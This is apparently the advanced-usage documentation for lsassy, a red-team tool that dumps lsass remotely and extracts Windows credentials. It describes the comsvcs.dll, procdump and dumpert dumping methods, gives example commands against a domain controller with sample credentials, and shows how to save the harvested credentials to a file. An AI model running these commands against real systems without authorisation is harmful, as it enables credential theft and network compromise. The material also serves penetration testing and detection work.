# Advanced Usage

Different lsass dumping methods are implemented in **lsassy**, and some option are provided to give control to the user on how the tool will proceed.

## Internal working

**lsassy** is divided in modules

```
                   +-----------+
                   |   Writer  |
                   +-----+-----+
                         |
                         |
 +----------+      +-----+-----+    +------------+
 |  Parser  |------|   Core    |----| Connection |
 +----------+      +-----+-----+    +------------+
                         |
                         |
                   +-----------+    +----------+
                   |   Dumper  |----|   File   |
                   +-----+-----+    +----------+
                         |
                         |
                   +-----------+
                   |    Exec   |-+
                   |  Methods  | |-+
                   +-----+-----+ | |
                     +-----------+ |
                      +------------+
```

### Core module

This module is the orchestrator. It creates lsassy class with provided arguments and options, and then calls the different modules to retrieve credentials.

### Logger module

This module is used for logging purpose.

### Connection module

This is a layer built over Impacket to handle connections to remote host and low level file operation

### File module

This is a layer built over Impacket to behave like a python built-in file object. It overrides methods like open, read, seek, or close.

### Dumper module

This module is where all the dumping logic happens. Depending on the method used, it will execute code on remote host to dump lsass using provided method.

### Parser module

This module relies on pypykatz and uses **lsassy** file module to remotely parse lsass dump

### Writer module

This module handles the output part, either to the screen in different formats and/or write results to a file

## Dumping methods

This tool can dump lsass in different ways.

Dumping methods (`-m` or `--method`)
* **0**: Try all methods (dll then procdump then dumpert) to dump lsass, stop on success (Requires --procdump if dll method fails, --dumpert if procdump method fails)
* **1**: comsvcs.dll method, stop on success (default)
* **2**: Procdump method, stop on success (Requires --procdump)
* **3**: comsvcs.dll + Powershell method, stop on success
* **4**: comsvcs.dll + cmd.exe method
* **4**: comsvcs.dll + cmd.exe method
* **5**: dumpert method (Requires --dumpert)

### comsvcs.dll method

This method **only uses built-in Windows files** to extract remote credentials. It uses **minidump** function from **comsvcs.dll** to dump **lsass** process.

This method can only be used when context has **SeDebugPrivilege**. This privilege is either in Powershell local admin context, or cmd.exe SYSTEM context.

Two execution methods can be used.
1. **WMIExec** with cmd.exe (no SeDebugPrivilege), or powershell (SeDebugPrivilege)
2. **ScheduledTasks** with SYSTEM context (SeDebugPrivilege)

### Procdump method

This method uploads **procdump.exe** from SysInternals to dump **lsass** process. It will first try to execute
procdump using WMI, and if it fails it will create a remote task, execute it and delete it.

### Dumpert method

This method uploads **dumpert.exe** from [outflanknl](https://github.com/outflanknl/Dumpert) to dump **lsass** process. It will first try to execute procdump using WMI, and if it fails it will create a remote task, execute it and delete it.


#### Examples

```bash
lsassy -d adsec.local -u pixis -p h4cknd0 dc01.adsec.local -m 0 --procdump /opt/Sysinternals/procdump.exe --dumpert /opt/Sysinternals/dumpert.exe
lsassy -d adsec.local -u pixis -p h4cknd0 dc01.adsec.local -m 1
lsassy -d adsec.local -u pixis -p h4cknd0 dc01.adsec.local -m 2 --procdump /opt/Sysinternals/procsdump.exe
lsassy -d adsec.local -u pixis -p h4cknd0 dc01.adsec.local -m 3
lsassy -d adsec.local -u pixis -p h4cknd0 dc01.adsec.local -m 4
lsassy -d adsec.local -u pixis -p h4cknd0 dc01.adsec.local -m 5 --dumpert /opt/Sysinternals/dumpert.exe
```

## Output

### Screen format

**lsassy** can output credentials in different formats using `--format` flag

#### Pretty

Default format, nice and clean credentials are displayed with golden colors. In credz we trust.

```
lsassy [-d domain] -u user -p password --format pretty targets
```

#### Json

Displays result in json format. Can be useful when called from a script
```
lsassy [-d domain] -u user -p password --format json targets
```

#### Grep

Grepable output that can be useful in one-liners

```
lsassy [-d domain] -u user -p password --format grep targets
```

#### None

Doesn't display the result. Useful when using `--outfile`
```
lsassy [-d domain] -u user -p password targets --format none
```

### Save in a file

Saves the result in a grepable format in provided file (`--outfile`)
```
lsassy [-d domain] -u user -p password targets --format none --outfile /tmp/credentials.txt
```

### Raw results

If you want to get all the results found in lsass dump, without filtering, you can use the `--raw` flag
```
lsassy [-d domain] -u user -p password targets --raw
```

## Timeout

It happens that targets are slow systems that take a while to dump lsass. If that happens, you can use the `--timeout` flag that will tell **lsassy** to wait `n` seconds before considering that the dump failed.

```
lsassy [-d domain] -u user -p password --timeout <N (seconds)> targets
```